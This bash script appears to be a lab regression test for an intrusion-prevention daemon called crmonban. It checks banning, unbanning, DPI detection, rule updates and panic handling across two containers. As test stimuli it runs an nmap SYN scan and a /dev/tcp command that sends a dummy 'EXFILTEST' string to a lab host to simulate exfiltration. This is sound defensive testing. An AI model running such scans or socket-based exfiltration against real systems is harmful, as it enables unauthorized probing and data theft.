#!/bin/bash
# Lab regression battery for crmonban PR-A build (panic policy, main a654ce8).
# Run on the Incus host. Steps are numbered; each prints PASS/FAIL lines.
set -u
M="incus exec monban --"
A="incus exec artex --"
log() { echo; echo "===== $* ====="; }

log "0. baseline: flush bans, daemon state"
$M /usr/local/bin/crmonban flush --yes
$M systemctl is-active crmonban
$M /usr/local/bin/crmonban list

log "1. scan -> ban (log monitor + packet engine)"
$A nmap -sS -p1-50 -Pn --max-retries 0 198.18.66.1
sleep 6
$M /usr/local/bin/crmonban list
if $M /usr/local/bin/crmonban list 2>/dev/null | grep -q "198.18.66.10"; then
  echo "PASS: scanner banned"
else
  echo "FAIL: scanner not banned"
fi

log "1b. enforcement: artex blocked"
if $A timeout 4 ping -c1 -W2 198.18.66.1 >/dev/null 2>&1; then
  echo "FAIL: artex can still reach gateway while banned"
else
  echo "PASS: artex traffic dropped"
fi

log "1c. flush restores"
$M /usr/local/bin/crmonban flush --yes
sleep 2
if $A timeout 4 ping -c1 -W2 198.18.66.1 >/dev/null 2>&1; then
  echo "PASS: unban restored connectivity"
else
  echo "FAIL: still blocked after flush"
fi

log "2. DPI exfil pattern: exactly-once detection + ban"
$A bash -c 'exec 3<>/dev/tcp/198.18.77.10/80; printf "EXFILTEST-12345\r\n" >&3; timeout 2 cat <&3 >/dev/null; exec 3<&-' || true
sleep 4
$M /usr/local/bin/crmonban list
if $M /usr/local/bin/crmonban list 2>/dev/null | grep -q "198.18.66.10"; then
  echo "PASS: exfil source banned"
else
  echo "FAIL: exfil source not banned"
fi
echo "--- exfil-test journal lines (dedup check: expect ONE detection) ---"
$M sh -c "journalctl -u crmonban --since '-2 min' --no-pager | grep -ci 'exfil-test'" || true

log "2b. enforcement + restore"
if $A timeout 4 curl -s -o /dev/null http://198.18.77.10/ 2>/dev/null; then
  echo "FAIL: artex can still reach target while banned"
else
  echo "PASS: artex blocked after DPI ban"
fi
$M /usr/local/bin/crmonban flush --yes
sleep 2
if $A timeout 6 curl -s -o /dev/null -w "%{http_code}" http://198.18.77.10/ 2>/dev/null | grep -q 200; then
  echo "PASS: transit restored"
else
  echo "FAIL: transit not restored"
fi

log "3. ET rules update clean (no FP bans), DPI live"
$M /usr/local/bin/crmonban rules update
$M /usr/local/bin/crmonban rules status | head -5
sleep 2
BANS=$($M /usr/local/bin/crmonban list 2>/dev/null | grep -c "198\.\|151\.\|199\." || true)
echo "bans after ET download: $BANS (expect 0)"
$M /usr/local/bin/crmonban list

log "4. panic policy: no panics, counter present"
$M sh -c "journalctl -u crmonban --since '-30 min' --no-pager | grep -i panic | head -5" || true
echo "(expect no panic lines above)"
$M sh -c "curl -s http://127.0.0.1:3001/api/stats 2>/dev/null | head -c 600; echo" || true

log "5. daemon still healthy; dashboard reachable from host"
$M systemctl is-active crmonban
curl -s -o /dev/null -w "dashboard: %{http_code}\n" http://192.168.42.7:3001/ || true

log "DONE"
